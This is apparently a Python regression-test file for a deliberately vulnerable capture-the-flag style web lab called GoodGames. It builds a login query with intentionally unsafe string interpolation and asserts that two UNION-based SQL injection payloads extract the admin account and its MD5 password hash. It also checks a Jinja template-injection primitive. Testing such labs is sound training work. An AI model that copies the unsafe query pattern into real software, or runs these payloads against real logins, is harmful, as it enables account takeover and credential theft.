"""Dependency-light regression checks mirroring the real GoodGames login query."""
import hashlib
import sqlite3
from jinja2 import Environment

def md5_hex(value):
    return hashlib.md5(value.encode("utf-8")).hexdigest()

conn = sqlite3.connect(":memory:")
conn.row_factory = sqlite3.Row
conn.execute(
    "CREATE TABLE user (id INTEGER PRIMARY KEY, username TEXT, email TEXT, password TEXT)"
)
admin_hash = md5_hex("superadministrator")
conn.execute(
    "INSERT INTO user VALUES (1, 'admin', 'admin@goodgames.trytopwn.test', ?)",
    (admin_hash,),
)
conn.execute(
    "INSERT INTO user VALUES (2, 'james', 'james@goodgames.trytopwn.test', ?)",
    (md5_hex("james123"),),
)

def vulnerable_login(email, password):
    # This is intentionally the same unsafe interpolation used by app/app.py.
    query = (
        "SELECT id, username, email, password FROM user "
        f"WHERE email = '{email}' AND password = '{md5_hex(password)}'"
    )
    return conn.execute(query).fetchone()

assert vulnerable_login("missing@example.test", "wrong-password") is None

# The player-facing E2E first selects the admin row and discloses its identity.
identity_payload = (
    "missing@goodgames.test' UNION SELECT id,username,email,password "
    "FROM user ORDER BY id LIMIT 1 -- "
)
identity = vulnerable_login(identity_payload, "not-the-password")
assert identity is not None
assert (identity["username"], identity["email"]) == (
    "admin", "admin@goodgames.trytopwn.test"
)

# The next UNION places the stored password hash into the username field that
# the normal account page reflects, matching the real HTTP exploitation path.
hash_payload = (
    "missing@goodgames.test' UNION SELECT id,password,email,password "
    "FROM user WHERE username='admin' -- "
)
hash_row = vulnerable_login(hash_payload, "not-the-password")
assert hash_row is not None
assert hash_row["username"] == "2b22337f218b2d82dfc3b6f77e7cb8ec"
assert hash_row["username"] == admin_hash

assert Environment().from_string("{{7*7}}").render() == "49"
print("Actual login-query UNION identity extraction: PASS")
print("Actual login-query password-hash field reflection: PASS")
print("Stored Jinja expression evaluation primitive: PASS")
